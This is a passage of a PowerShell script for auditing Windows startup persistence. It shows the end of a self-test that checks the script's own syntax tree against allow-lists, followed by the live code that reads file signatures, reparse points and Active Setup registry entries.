        if ($n -is [System.Management.Automation.Language.ConvertExpressionAst] -and @('int', 'uint32') -ccontains $n.Type.TypeName.FullName) { return $true }
        if ($n -is [System.Management.Automation.Language.VariableExpressionAst] -and $n.VariablePath.UserPath -cmatch '^script:Max[A-Za-z]+$') { return $true }
        if ($n -is [System.Management.Automation.Language.BinaryExpressionAst]) {
            if (@('Minus', 'Multiply', 'Divide', 'Rem', 'Band', 'Bor') -ccontains [string]$n.Operator) { return $true }
            if ([string]$n.Operator -ceq 'Plus') { return ((NumberLike $n.Left) -or (NumberLike $n.Right)) }
        }
        return $false
    }
    function EqSafe { param($Node, [string]$Op)
        $n = Unwrap $Node
        if (NumberLike $n) { return $true }
        if ($n -is [System.Management.Automation.Language.VariableExpressionAst] -and @('null', 'true', 'false') -ccontains $n.VariablePath.UserPath.ToLowerInvariant()) { return $true }
        if ($n -is [System.Management.Automation.Language.StringConstantExpressionAst] -and $stateWords -ccontains $n.Value) { return $true }
        # One character against one character, and only with the operator
        # that does not fold case.
        if ($n -is [System.Management.Automation.Language.ConvertExpressionAst] -and $n.Type.TypeName.FullName -ceq 'char' -and ($Op -ceq 'Ceq' -or $Op -ceq 'Cne')) { return $true }
        return $false
    }

    $viol = New-Object System.Collections.Generic.List[string]
    $seen = @{ commands = 0; types = 0; methods = 0; operators = 0; patterns = 0; injected = 0 }
    function Bad { param($Node, [string]$Zone, [string]$What) $viol.Add("$What in $Zone (line $($Node.Extent.StartLineNumber))") }

    # Every function outside the self-test is on exactly one of the two lists.
    $topFns = @($fnSpans | Where-Object { $spanStart.Contains($_.Extent.StartOffset) })
    $topNames = @($spanName.ToArray())
    $unlisted = @($topNames | Where-Object { -not ($pure -ccontains $_) -and -not ($live -ccontains $_) })
    $stale = @(($pure + $live) | Where-Object { -not ($topNames -ccontains $_) })
    $both = @($pure | Where-Object { $live -ccontains $_ })
    $twice = @($topNames | Group-Object | Where-Object { $_.Count -gt 1 } | ForEach-Object { $_.Name })
    T 'every function of this tool is on exactly one list: pure (judges text, touches nothing) or a door (touches the registry or the disk)' ($selfIf.Count -eq 1 -and @($perr).Count -eq 0 -and $unlisted.Count -eq 0 -and $stale.Count -eq 0 -and $both.Count -eq 0 -and $twice.Count -eq 0 -and $pure.Count -eq 73) ("unlisted: " + ($unlisted -join ',') + " | listed but not defined: " + ($stale -join ',') + " | on both: " + ($both -join ',') + " | defined twice: " + ($twice -join ','))
    # A pure function defined before the self-test block and a door defined
    # after it, except the pinned registry helpers the report needs.
    $misplaced = @($topFns | Where-Object { ($pure -ccontains $_.Name) -and $_.Extent.StartOffset -gt $selfStart } | ForEach-Object { $_.Name })
    T 'every pure function is defined above the self-test, so the self-test runs the code the audit runs' ($misplaced.Count -eq 0) ($misplaced -join ',')

    foreach ($n in $ast.FindAll({ param($x) $true }, $true)) {
        $z = ZoneOf $n
        if (-not (Checked $z)) { continue }
        $t = $n.GetType().Name
        if ($t -ceq 'CommandAst') {
            $seen.commands++
            if ($n.Redirections.Count) { Bad $n $z 'a redirection' }
            $op = [string]$n.InvocationOperator
            if ($op -cne 'Unknown') {
                $first = $n.CommandElements[0]
                $name = ''
                if ($first -is [System.Management.Automation.Language.VariableExpressionAst]) { $name = [string]$first.VariablePath.UserPath }
                if ($op -ceq 'Ampersand' -and $name.Length -gt 0 -and $injected.ContainsKey($z) -and $injected[$z] -ccontains $name) { $seen.injected++ }
                else { Bad $n $z ("a call through '" + $n.CommandElements[0].Extent.Text + "'") }
                continue
            }
            $cn = $n.GetCommandName()
            if ($null -eq $cn -or -not ($n.CommandElements[0] -is [System.Management.Automation.Language.StringConstantExpressionAst]) -or [string]$n.CommandElements[0].StringConstantType -cne 'BareWord') { Bad $n $z ("a command whose name is not written out: " + $n.CommandElements[0].Extent.Text); continue }
            if ($z -ceq '(lists)') { Bad $n $z "the command $cn"; continue }
            if ($pure -ccontains $cn) { continue }
            if (-not ($okCommands -ccontains $cn)) { Bad $n $z "the command $cn"; continue }
            if ($cn -ceq 'New-Object') {
                $arg = ''
                if ($n.CommandElements.Count -ge 2) { $arg = [string]$n.CommandElements[1].Extent.Text }
                if (-not ($okNew -ccontains $arg.Trim("'"))) { Bad $n $z "New-Object $arg" }
            }
            continue
        }
        if ($t -ceq 'TypeExpressionAst' -or $t -ceq 'TypeConstraintAst' -or $t -ceq 'AttributeAst') {
            $seen.types++
            $tn = [string]$n.TypeName.FullName
            $allowed = $okTypes; if ($z -ceq '(lists)') { $allowed = $okTopTypes }
            if (-not ($allowed -ccontains $tn)) { Bad $n $z "the type [$tn]" }
            continue
        }
        if ($t -ceq 'InvokeMemberExpressionAst') {
            $seen.methods++
            if (-not ($n.Member -is [System.Management.Automation.Language.StringConstantExpressionAst])) { Bad $n $z ('a method whose name is not written out: ' + $n.Member.Extent.Text); continue }
            $m = [string]$n.Member.Value
            if (-not ($okMethods -ccontains $m)) { Bad $n $z "the method .$m()"; continue }
            $argc = 0; if ($null -ne $n.Arguments) { $argc = $n.Arguments.Count }
            if (@('Trim', 'TrimEnd', 'TrimStart') -ccontains $m -and $argc -eq 0) { Bad $n $z ".$m() with no characters named (it would trim every kind of space)" }
            if ($methodHome.ContainsKey($m) -and -not ($methodHome[$m] -ccontains $z)) {
                # The one-character forms compare by character code.
                $charArg = ($argc -ge 1 -and $n.Arguments[0] -is [System.Management.Automation.Language.ConvertExpressionAst] -and $n.Arguments[0].Type.TypeName.FullName -ceq 'char')
                if (-not ($charArg -and @('IndexOf', 'LastIndexOf') -ccontains $m)) { Bad $n $z ".$m() outside the function that makes it exact" }
            }
            continue
        }
        if ($t -ceq 'MemberExpressionAst') {
            if ($n.Static) {
                $m = ''
                if ($n.Member -is [System.Management.Automation.Language.StringConstantExpressionAst]) { $m = [string]$n.Member.Value }
                if (-not ($okStatic.ContainsKey($m) -and $okStatic[$m] -ccontains $z)) { Bad $n $z ("the static member ::" + $n.Member.Extent.Text) }
            } elseif (-not ($n.Member -is [System.Management.Automation.Language.StringConstantExpressionAst])) { Bad $n $z ('a property whose name is not written out: ' + $n.Member.Extent.Text) }
            continue
        }
        if ($t -ceq 'BinaryExpressionAst') {
            $seen.operators++
            $op = [string]$n.Operator
            if (-not ($okBinary -ccontains $op)) { Bad $n $z ("the operator " + $n.ErrorPosition.Text + " (it compares by language rules, or is not on the list)"); continue }
            if (@('Ieq', 'Ine', 'Ceq', 'Cne') -ccontains $op -and -not ((EqSafe $n.Left $op) -or (EqSafe $n.Right $op))) { Bad $n $z ("'" + $n.Extent.Text + "': -eq on text (use Test-Same)") }
            if (@('Igt', 'Ige', 'Ilt', 'Ile') -ccontains $op -and -not ((NumberLike $n.Left) -or (NumberLike $n.Right))) { Bad $n $z ("'" + $n.Extent.Text + "': an ordering of text") }
            if (@('Cmatch', 'Cnotmatch', 'Creplace', 'Csplit') -ccontains $op) {
                $r = $n.Right
                if ($r -is [System.Management.Automation.Language.ArrayLiteralAst]) { $r = $r.Elements[0] }
                if ($r -is [System.Management.Automation.Language.StringConstantExpressionAst]) {
                    $seen.patterns++
                    $pf = PatternFault ([string]$r.Value) ($z -ceq 'Get-OneLine')
                    if ($pf.Length -gt 0) { Bad $n $z "a pattern with $pf" }
                }
            }
            continue
        }
        if ($t -ceq 'UnaryExpressionAst') { if (-not ($okUnary -ccontains [string]$n.TokenKind)) { Bad $n $z ("the operator " + [string]$n.TokenKind) }; continue }
        if ($t -ceq 'VariableExpressionAst') {
            $vp = $n.VariablePath
            if ($vp.IsDriveQualified -and [string]$vp.DriveName -cne 'env') { Bad $n $z ("the variable " + $n.Extent.Text) }
            elseif ($badVars -ccontains [string]$vp.UserPath) { Bad $n $z ("the variable " + $n.Extent.Text) }
            continue
        }
        if (@('SwitchStatementAst', 'TrapStatementAst', 'DataStatementAst', 'UsingExpressionAst', 'FileRedirectionAst', 'MergingRedirectionAst', 'DynamicKeywordStatementAst', 'ConfigurationDefinitionAst', 'TypeDefinitionAst', 'UsingStatementAst') -ccontains $t) { Bad $n $z $t; continue }
        # A pattern handed to [regex]:: by a variable is one of the lists,
        # checked below; one written out here is checked here.
        if ($t -ceq 'StringConstantExpressionAst' -and $z -ceq '(lists)') {
            $asg = $n.Parent
            while ($null -ne $asg -and -not ($asg -is [System.Management.Automation.Language.AssignmentStatementAst])) { $asg = $asg.Parent }
            if ($null -ne $asg -and $asg.Left.Extent.Text -cmatch '^\$script:(ToolContent|PowerShellContent|StagingRx|InterpreterRx|UserWritableWindowsRx|DeviceNameRx|Rx[A-Za-z]+)$') {
                $seen.patterns++
                $pf = PatternFault ([string]$n.Value) ($asg.Left.Extent.Text -cmatch 'ToolContent|PowerShellContent')
                if ($pf.Length -gt 0) { Bad $n $z ("a pattern with $pf in " + $asg.Left.Extent.Text) }
            }
        }
    }
    # [regex]::Match / Matches / Replace with a pattern written in place.
    foreach ($n in $ast.FindAll({ param($x) $x -is [System.Management.Automation.Language.InvokeMemberExpressionAst] -and $x.Static -and $x.Expression.Extent.Text -ceq '[regex]' }, $true)) {
        $z = ZoneOf $n
        if (-not (Checked $z)) { continue }
        if ($null -eq $n.Arguments -or $n.Arguments.Count -lt 2 -or $n.Arguments.Count -gt 3) { Bad $n $z 'a [regex] call with options'; continue }
        $pa = $n.Arguments[1]
        if ($pa -is [System.Management.Automation.Language.StringConstantExpressionAst]) {
            $seen.patterns++
            $pf = PatternFault ([string]$pa.Value) $false
            if ($pf.Length -gt 0) { Bad $n $z "a pattern with $pf" }
        }
    }
    T 'the pure functions use only the listed commands, types, methods and operators: no door to the disk but the injected probes, and no comparison by language rules (read from this file''s own syntax tree)' ($viol.Count -eq 0) (($viol | Select-Object -First 8) -join ' | ')
    T 'and the reading was not empty: it saw the commands, types, methods, operators, patterns and probe calls of those functions' ($seen.commands -gt 250 -and $seen.types -gt 300 -and $seen.methods -gt 150 -and $seen.operators -gt 400 -and $seen.patterns -gt 70 -and $seen.injected -eq 7) ("commands $($seen.commands), types $($seen.types), methods $($seen.methods), operators $($seen.operators), patterns $($seen.patterns), probe calls $($seen.injected)")

    # The doors are opened from named places only.
    $callers = @{}
    foreach ($c in $ast.FindAll({ param($x) $x -is [System.Management.Automation.Language.CommandAst] }, $true)) {
        $z = ZoneOf $c
        if ($z -ceq '(selftest)') { continue }
        $cn = [string]$c.GetCommandName()
        if ($cn.Length -eq 0) { $cn = [string]$c.CommandElements[0].Extent.Text }
        if (-not $callers.ContainsKey($cn)) { $callers[$cn] = New-Object System.Collections.Generic.List[string] }
        if (-not $callers[$cn].Contains($z)) { $callers[$cn].Add($z) }
    }
    $pins = @{ 'Read-ImageFacts' = @('Get-ImageFacts'); 'Get-ImageFacts' = @('(main)', 'Get-ServiceImageFacts'); 'Get-LongPath' = @('Read-ImageFacts'); 'Get-ReparseTag' = @('(main)')
               'Get-RegKeyLastWrite' = @('Get-WhenLine'); 'Get-PathLocality' = @('Test-LocalFilePath'); 'Test-LocalFilePath' = @('Get-WhenLine'); 'Get-WhenLine' = @('Get-KeyWhen', '(main)'); 'Get-KeyWhen' = @('(main)')
               'Read-RegValueState' = @('(main)'); 'Read-ActiveSetupRoot' = @('(main)'); 'Get-DriveKind' = @('(main)'); 'Get-SearchDirs' = @('(main)'); 'Read-RunValues' = @('(main)')
               'Read-StartupItems' = @('(main)'); 'Read-ShortcutLink' = @('Read-StartupItems'); 'Read-UrlFile' = @('Read-StartupItems'); 'Read-ShellFolderValue' = @('(main)'); 'Invoke-NativeStartupPart' = @('(main)')
               'Read-ServiceEntries' = @('(main)'); 'Read-ServiceValue' = @('Read-ServiceEntries'); 'Read-ServiceFailureActions' = @('Read-ServiceEntries'); 'Read-SvchostGroups' = @('(main)'); 'Get-ServiceImageFacts' = @('(main)'); 'Get-MsixKind' = @('Get-ServiceImageFacts')
               'Open-ServiceKey' = @('Read-ServiceEntries', 'Read-SvchostGroups'); 'Read-MachineEnvironment' = @('(main)'); 'Test-BlockMapFile' = @('Get-ServiceImageFacts'); 'Test-PackageChain' = @('Test-BlockMapFile'); 'Get-PinnedRoots' = @('Test-PackageChain'); 'Get-ImprintHasher' = @('Test-PackageChain') }
    $pinFault = New-Object System.Collections.Generic.List[string]
    foreach ($k in @($pins.Keys)) {
        $have = @(); if ($callers.ContainsKey($k)) { $have = @($callers[$k].ToArray()) }
        if ($have.Count -eq 0) { $pinFault.Add("$k is never called") }
        foreach ($h in $have) { if (-not ($pins[$k] -ccontains $h)) { $pinFault.Add("$k is called from $h") } }
    }
    # The live half may run only these commands outside its functions: adding
    # a file command there has to change this list.
    $okMain = @('Get-EnvNulLine', 'Get-MaxSev', 'Read-RegValueState', 'Get-BootReport', 'Write-WhenCaveat', 'Get-WhenLine', 'Get-KeyWhen', 'Get-CleanText', 'Get-OpenPath', 'Write-Marker', 'Read-ActiveSetupRoot', 'Get-ActiveSetupReport',
                'Select-Object', 'Join-WinPath', 'Get-SearchDirs', 'Get-FileFacts', 'Get-ImageFacts', 'Get-DriveKind', 'New-Object', 'Get-NormalWinPath', 'Test-InList', 'Test-Same', 'Get-OneLine',
                'Get-ReparseTag', 'Test-Present', 'Get-AsciiFold', 'Where-Object', 'Get-TokenElevated', 'Read-RunValues', 'Get-RunReport', 'Read-StartupItems', 'Get-StartupReport', 'Read-ShellFolderValue', 'Invoke-NativeStartupPart',
                'Read-ServiceEntries', 'Read-SvchostGroups', 'Get-ServiceImageFacts', 'Get-ServiceReport', 'Read-MachineEnvironment', 'Get-KeyWhen', 'Expand-WithTable')
    $mainBad = @($callers.Keys | Where-Object { $callers[$_].Contains('(main)') -and -not ($okMain -ccontains $_) })
    T 'the doors are opened from named places only: the file reader from the cached probe, the probe from the live half, and the live half runs no command that is not on its list' ($pinFault.Count -eq 0 -and $mainBad.Count -eq 0) ((@($pinFault.ToArray()) + @($mainBad | ForEach-Object { "main runs $_" })) -join ' | ')

    # Whose token: -Elevated left at -1 asks it.
    T 'with -Elevated left at -1 the token is asked: an administrator''s' ((Get-TokenElevated -1 { $true }) -eq $true) ''
    T 'with -Elevated left at -1 the token is asked: a standard user''s' ((Get-TokenElevated -1 { $false }) -eq $false) ''
    T 'a token that cannot be asked counts as an administrator''s, so a refused folder is a raised gap' ((Get-TokenElevated -1 { throw 'no token' }) -eq $true) ''
    T '-Elevated 1 and 0 are taken as given, whatever the token says' (((Get-TokenElevated 1 { $false }) -eq $true) -and ((Get-TokenElevated 0 { $true }) -eq $false)) ''

    $env:SystemRoot = $savedSR; $env:APPDATA = $savedAD; $env:DZ_BAS_LONG = $savedPV; $env:windir = $savedWD
    $env:PUBLIC = $savedPU; ${env:ProgramFiles(x86)} = $savedPF86; $env:USERPROFILE = $savedUP; $env:ProgramData = $savedPD
    if ($fails) { Write-Output "[FAIL] $fails boot_activesetup_check self-test expectation(s) unmet"; exit 1 }
    Write-Output "[OK] boot_activesetup_check self-test: Windows' own entries read clean on a pretend disk that says 'absent' by default, every hostile line is raised, and no path that is not a plain local file was opened.$cultureNote"
    exit 0
}

# ---- live readers --------------------------------------------------------
# Everything below that touches a file is reached only through Get-FileFacts
# (so only for a plain path on a local fixed drive) or is handed a path that
# has already been through it. -SelfTest pins who may call what.
# NOT CLOSED: a folder turned into a link between the walk and the read that
# follows it. Whoever can do that while the audit runs can still lead a read
# elsewhere; Windows offers no way to refuse links on the way to a file.

# A 32-bit PowerShell on a 64-bit Windows is shown SysWOW64 under the name
# System32; Sysnative is the real one. Strings only.
$script:wow64 = ([Environment]::Is64BitOperatingSystem -and -not [Environment]::Is64BitProcess)
$script:sys32Dir = Join-WinPath $env:SystemRoot 'System32'
$script:sysNative = Join-WinPath $env:SystemRoot 'Sysnative'
function Get-OpenPath {
    param([string]$Path)
    if ($script:wow64 -and $Path.StartsWith($script:sys32Dir + '\', [StringComparison]::OrdinalIgnoreCase)) { return ($script:sysNative + $Path.Substring($script:sys32Dir.Length)) }
    return $Path
}
function Get-LogicalPath {
    param([string]$Path)
    if ($script:wow64 -and $Path.StartsWith($script:sysNative + '\', [StringComparison]::OrdinalIgnoreCase)) { return ($script:sys32Dir + $Path.Substring($script:sysNative.Length)) }
    return $Path
}

# The path as the disk itself names it: every folder and the file under its
# long name. A short (8.3) name names the same file as its long form -- and a
# short name can be set to anything, with no '~' in it -- while the folder
# tests are by name. Any failure keeps the path as given, which can only make
# a verdict more cautious: a path SPELLED as an administrator-only folder is
# that folder (a short name cannot equal another entry's long name).
function Get-LongPath {
    param([string]$Path)
    try {
        if (-not ([System.Management.Automation.PSTypeName]'DozeSec.LongPath').Type) {
            Add-Type -ErrorAction Stop -Namespace DozeSec -Name LongPath -MemberDefinition @'
[DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
public static extern uint GetLongPathName(string lpszShortPath, System.Text.StringBuilder lpszLongPath, uint cchBuffer);
'@
        }
        $sb = New-Object System.Text.StringBuilder 1024
        $n = [DozeSec.LongPath]::GetLongPathName($Path, $sb, 1024)
        if ($n -gt 0 -and $n -lt 1024) { return $sb.ToString() }
    } catch {}
    return $Path
}

# Pinned shared copy (tools/lint_shared_copies.ps1): file_walk_check's.
function Get-ReparseTag {
    param([string]$Path)
    try {
        if (-not ('DozeSec.ReparseTag' -as [type])) {
            Add-Type -ErrorAction Stop -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
namespace DozeSec {
    public static class ReparseTag {
        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        struct WIN32_FIND_DATAW {
            public uint dwFileAttributes;
            public System.Runtime.InteropServices.ComTypes.FILETIME c, a, w;
            public uint nFileSizeHigh, nFileSizeLow, dwReserved0, dwReserved1;
            [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 260)] public string cFileName;
            [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 14)] public string cAlternateFileName;
        }
        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        static extern IntPtr FindFirstFileW(string name, out WIN32_FIND_DATAW data);
        [DllImport("kernel32.dll")]
        static extern bool FindClose(IntPtr h);
        public static long Get(string path) {
            WIN32_FIND_DATAW d;
            IntPtr h = FindFirstFileW(path, out d);
            if (h == new IntPtr(-1)) { return -1; }
            FindClose(h);
            if ((d.dwFileAttributes & 0x400) == 0) { return 0; }
            return (long)d.dwReserved0;
        }
    }
}
'@
        }
        $p = $Path
        if ($p.Length -ge 248 -and -not $p.StartsWith('\\')) { $p = '\\?\' + $p }
        $r = [DozeSec.ReparseTag]::Get($p)
        if ($r -lt 0) { return $null }
        return [uint32]$r
    } catch { return $null }
}

function Get-DriveKind {
    param([string]$Letter)
    try { return [string](New-Object System.IO.DriveInfo ($Letter + ':\')).DriveType } catch { return '' }
}

# The three questions Get-PathWalk asks of the disk. Each is asked only about
# a path whose every folder above has already been looked at.
#   attributes: "not found" is told apart from every other failure.
$attrLive = {
    param([string]$p)
    try { return @{ Ok = $true; Value = [int][IO.File]::GetAttributes((Get-OpenPath $p)) } }
    catch [System.IO.FileNotFoundException] { return @{ Missing = $true } }
    catch [System.IO.DirectoryNotFoundException] { return @{ Missing = $true } }
    catch [System.UnauthorizedAccessException] { return @{ Ok = $false; Denied = $true; Why = (Get-OneLine $_.Exception.Message) } }
    catch { return @{ Ok = $false; Why = (Get-OneLine $_.Exception.Message) } }
}
#   the reparse tag, read from the listing of the folder above (the link
#   itself is not opened).
$tagLive = { param([string]$p) return (Get-ReparseTag (Get-OpenPath $p)) }
#   the names a folder holds, as the disk spells them. A folder with more
#   names than any program folder has is not listed to the end.
$script:MaxListed = 100000
$listLive = {
    param([string]$dir)
    try {
        $names = New-Object System.Collections.Generic.List[string]
        foreach ($e in [IO.Directory]::EnumerateFileSystemEntries((Get-OpenPath $dir))) {
            $s = [string]$e
            $names.Add($s.Substring($s.LastIndexOf([char]92) + 1))
            if ($names.Count -gt $script:MaxListed) { return @{ Ok = $false; Why = "the folder holds more than $($script:MaxListed) names" } }
        }
        return @{ Ok = $true; Names = @($names.ToArray()) }
    }
    catch [System.IO.DirectoryNotFoundException] { return @{ Missing = $true } }
    catch [System.UnauthorizedAccessException] { return @{ Ok = $false; Denied = $true; Why = (Get-OneLine $_.Exception.Message) } }
    catch { return @{ Ok = $false; Why = (Get-OneLine $_.Exception.Message) } }
}

# Signing a file means reading all of it. No program this check knows is a
# hundredth of this size; a StubPath can name a disk image.
$script:MaxSignedBytes = 268435456

# Facts about one file: signed|unsigned|unverified|absent|unread|dir|reparse.
# Called only through Get-FileFacts, so only for a normalised plain path on a
# local fixed drive.
function Read-ImageFacts {
    param([string]$Path)
    # 1. The walk, before anything is opened: links, and folder names that
    #    end in a space or a period.
    $w = Get-PathWalk $Path $attrLive $tagLive $listLive
    if ($w.State -eq 'reparse') { return @{ State = 'reparse'; Link = [string]$w.Link } }
    if ($w.State -eq 'unread') { return @{ State = 'unread'; Why = [string]$w.Why; Denied = [bool]$w.Denied } }
    $open = Get-OpenPath $Path
    if ($w.State -eq 'absent' -or $w.Leaf -eq 'missing') {
        # Not there. The part of the path that IS there is named the way the
        # disk names it, so a short name cannot hide which folder a file
        # would be placed in.
        $real = $Path
        $have = [string]$w.Have
        if ($have.Length -gt 0 -and $have.Length -le $Path.Length) { $real = (Get-LogicalPath (Get-LongPath (Get-OpenPath $have))) + $Path.Substring($have.Length) }
        if ($w.State -eq 'absent') { return @{ State = 'absent'; RealPath = $real } }
        # The file itself: absent only when its folder also lists no such
        # name. Asked by name and asked by listing are two different
        # questions, and a file hidden from one of them is not "absent".
        $pl = & $listLive ($Path.Substring(0, $Path.LastIndexOf([char]92) + 1))
        if (-not ($pl -is [hashtable])) { return @{ State = 'unread'; Why = 'its folder could not be listed' } }
        if ($pl.Missing) { return @{ State = 'absent'; RealPath = $real } }
        if (-not $pl.Ok) { return @{ State = 'unread'; Why = ('its folder could not be listed, so whether the file is there is not known (' + [string]$pl.Why + ')'); Denied = [bool]$pl.Denied } }
        $leafName = $Path.Substring($Path.LastIndexOf([char]92) + 1)
        foreach ($nm in @($pl.Names)) {
            if (Test-SameName ([string]$nm) $leafName) { return @{ State = 'unread'; Why = 'its folder lists that name, yet asking for the file by name finds nothing' } }
        }
        return @{ State = 'absent'; RealPath = $real }
    }
    # 2. It is there.
    $it = $null
    try { $it = Get-Item -LiteralPath $open -Force -ErrorAction Stop }
    catch { return @{ State = 'unread'; Why = (Get-OneLine $_.Exception.Message) } }
    if ($it.PSIsContainer) { return @{ State = 'dir' } }
    $real = Get-LogicalPath (Get-LongPath $open)
    $size = [long]-1
    try { $size = [long]$it.Length } catch { $size = [long]-1 }
    if ($size -lt 0 -or $size -gt $script:MaxSignedBytes) { return @{ State = 'unverified'; Why = 'the file is larger than 256 MB (or its size could not be read), so its signature was not checked'; RealPath = $real } }
    # 3. Who signed it, by Windows' own answer.
    $sig = $null
    try { $sig = Get-AuthenticodeSignature -LiteralPath $open -ErrorAction Stop }
    catch { return @{ State = 'unverified'; Why = (Get-OneLine $_.Exception.Message); RealPath = $real } }
    if ($null -eq $sig) { return @{ State = 'unverified'; Why = 'no signature answer'; RealPath = $real } }
    if ([string]$sig.Status -cne 'Valid' -or -not $sig.SignerCertificate) { return @{ State = 'unsigned'; Status = [string]$sig.Status; RealPath = $real } }
    # The signer's name, read two ways that must agree. The subject line is
    # text with separators, and a name that holds one ("Microsoft Windows,
    # O=x") must not read as the name before it.
    $subj = [string]$sig.SignerCertificate.Subject
    $cn = $subj
    if ($subj -cmatch '(?:^|,\s*)CN=(.+?)(?:,\s*[A-Za-z0-9.]+=|$)') { $cn = $Matches[1].Trim(' ').Trim('"') }
    $simple = ''
    try { $simple = [string]$sig.SignerCertificate.GetNameInfo([System.Security.Cryptography.X509Certificates.X509NameType]::SimpleName, $false) } catch { $simple = '' }
    if (-not [string]::Equals($cn, $simple, [StringComparison]::Ordinal)) { $cn = "$simple [the certificate's subject reads: $subj]" }
    # The name the file was built under, from its version resource.
    $orig = ''; $product = ''
    try {
        $vi = [System.Diagnostics.FileVersionInfo]::GetVersionInfo($open)
        $orig = [string]$vi.OriginalFilename; $product = [string]$vi.ProductName
    } catch { $orig = ''; $product = '' }
    $os = $false
    try { $os = [bool]$sig.IsOSBinary } catch { $os = $false }
    # When the signing certificate ends, and whether a timestamp vouches that
    # the file was signed before then (the services part grades the two).
    $notAfter = $null
    try { $notAfter = [datetime]$sig.SignerCertificate.NotAfter } catch { $notAfter = $null }
    $stamped = $false
    try { $stamped = ($null -ne $sig.TimeStamperCertificate) } catch { $stamped = $false }
    return @{ State = 'signed'; CN = $cn; RealPath = $real; OriginalName = $orig; ProductName = $product; OsBinary = $os; NotAfter = $notAfter; Stamped = $stamped }
}

# One answer per path, and a ceiling on how many files are looked at: past
# it the answer is 'unread' (which is raised), and the gap is said.
$script:MaxLooks = 6000
$script:looks = 0
$script:budgetHit = $false
$script:factCache = New-Object 'System.Collections.Generic.Dictionary[string,object]' ([StringComparer]::Ordinal)
function Get-ImageFacts {
    param([string]$Path)
    if ($script:factCache.ContainsKey($Path)) { return $script:factCache[$Path] }
    if ($script:looks -ge $script:MaxLooks) { $script:budgetHit = $true; return @{ State = 'unread'; Why = "this check had looked at $($script:MaxLooks) files and stopped" } }
    $script:looks++
    $f = Read-ImageFacts $Path
    $script:factCache[$Path] = $f
    return $f
}

# One Installed Components root, through .NET so a component name is never a
# wildcard and one restricted component does not lose the rest. The StubPath
# is read as stored, with its kind: only text is a command. No more
# components are opened than any Windows holds; the rest is counted.
$script:MaxComponents = 4096
function Read-ActiveSetupRoot {
    param([string]$Root, [bool]$Required)
    $out = @{ Root = $Root; Required = $Required; State = 'ok'; Error = ''; Unread = @(); Entries = @(); More = 0 }
    $k = $null; $base = $null
    try {
        if ($Root -cmatch '^[Hh][Kk][Ll][Mm]:\\(.+)$') {
            # Through the 64-bit view on a 64-bit Windows: a 32-bit PowerShell
            # would otherwise be redirected to WOW6432Node and read that
            # twice, never the native key, and still print the all-clear.
            $rel = $Matches[1]
            $view = if ([Environment]::Is64BitOperatingSystem) { [Microsoft.Win32.RegistryView]::Registry64 } else { [Microsoft.Win32.RegistryView]::Default }
            try {
                $base = [Microsoft.Win32.RegistryKey]::OpenBaseKey([Microsoft.Win32.RegistryHive]::LocalMachine, $view)
                $k = $base.OpenSubKey($rel, $false)
            } catch { $out.State = 'unreadable'; $out.Error = ($_.Exception.GetType().Name + ': ' + $_.Exception.Message); return $out }
            if ($null -eq $k) { $out.State = 'nokey'; return $out }
        } else {
            try { $k = Get-Item -LiteralPath $Root -ErrorAction Stop }
            catch {
                if ($_.Exception -is [System.Management.Automation.ItemNotFoundException]) { $out.State = 'nokey'; return $out }
                $out.State = 'unreadable'; $out.Error = ($_.Exception.GetType().Name + ': ' + $_.Exception.Message); return $out
            }
        }
        $names = @()
        try {
            $count = [int]$k.SubKeyCount
            if ($count -gt 50000) { $out.State = 'unreadable'; $out.Error = "it holds $count components, more than any Windows -- not read"; return $out }
            $names = @($k.GetSubKeyNames())
        } catch { $out.State = 'unreadable'; $out.Error = ($_.Exception.GetType().Name + ': ' + $_.Exception.Message); return $out }
        $unread = New-Object System.Collections.Generic.List[string]
        $ents = New-Object System.Collections.Generic.List[object]
        $opened = 0
        foreach ($n in $names) {
            if ($opened -ge $script:MaxComponents) { $out.More = $names.Count - $opened; break }
            $opened++
            $sk = $null
            try {
                $sk = $k.OpenSubKey($n, $false)
                if ($null -eq $sk) { continue }
                $stub = ''; $stubKind = ''
                $has = $false
                foreach ($vn in @($sk.GetValueNames())) { if ([string]::Equals([string]$vn, 'StubPath', [StringComparison]::OrdinalIgnoreCase)) { $has = $true } }
                if ($has) {
                    $stubKind = [string]$sk.GetValueKind('StubPath')
                    if ($stubKind -ceq 'String' -or $stubKind -ceq 'ExpandString') { $stub = [string]$sk.GetValue('StubPath', '', [Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames) }
                }
                $inst = $sk.GetValue('IsInstalled', $null)
                $disp = $sk.GetValue('', $null)
                # Only a DWORD 0 is "switched off": Windows' own entries store
                # IsInstalled as a DWORD. Any other kind is graded as
                # installed, so a REG_SZ "0" cannot read as off while Windows
                # runs it.
                $iv = ''
                if ($null -ne $inst) {
                    $ik = [string]$sk.GetValueKind('IsInstalled')
                    $iv = if ($ik -ceq 'DWord') { [string]$inst } else { "${ik}:" + (@($inst) -join ' ') }
                }
                if ($stubKind.Length -gt 0) { $ents.Add(@{ Key = [string]$n; Name = (Get-OneLine ([string]$disp)); Stub = $stub; StubKind = $stubKind; IsInstalled = $iv }) }
            } catch { $unread.Add([string]$n) }
            finally { if ($sk) { $sk.Close() } }
        }
        $out.Unread = @($unread.ToArray()); $out.Entries = @($ents.ToArray())
        return $out
    } finally {
        if ($k) { try { $k.Close() } catch {} }
        if ($base) { try { $base.Close() } catch {} }
    }
}

# This account's search path for a name without a folder, in the order
# CreateProcess reads it: System32, the 16-bit System folder, the Windows
# folder, then PATH. NOT known here, and said in the lines that depend on it:
# the folder of the program that starts the command (searched first), the
# folder Windows starts it in, and another account's own PATH folders.
$script:MaxPathDirs = 200
# PATH entries that are not full paths (a bare "bin", a %VARIABLE% nothing
# defines): Windows reads them from the folder it starts a command in, which
# is not known here. They are said, not searched, and not called a gap --
# the folder a command starts in is already outside what this check sees.
$script:pathOdd = New-Object System.Collections.Generic.List[string]
function Get-SearchDirs {
    # (-Part Service passes the machine's PATH and Windows folder: a service
    # finds a program named without its folder there, not on this account's.)
    param([string]$PathText = [string]$env:PATH, [string]$Root = [string]$env:SystemRoot)
    $dirs = New-Object System.Collections.Generic.List[string]
    $s32 = $script:sys32Dir
    if ($PSBoundParameters.ContainsKey('Root')) { $s32 = Join-WinPath $Root 'System32' }
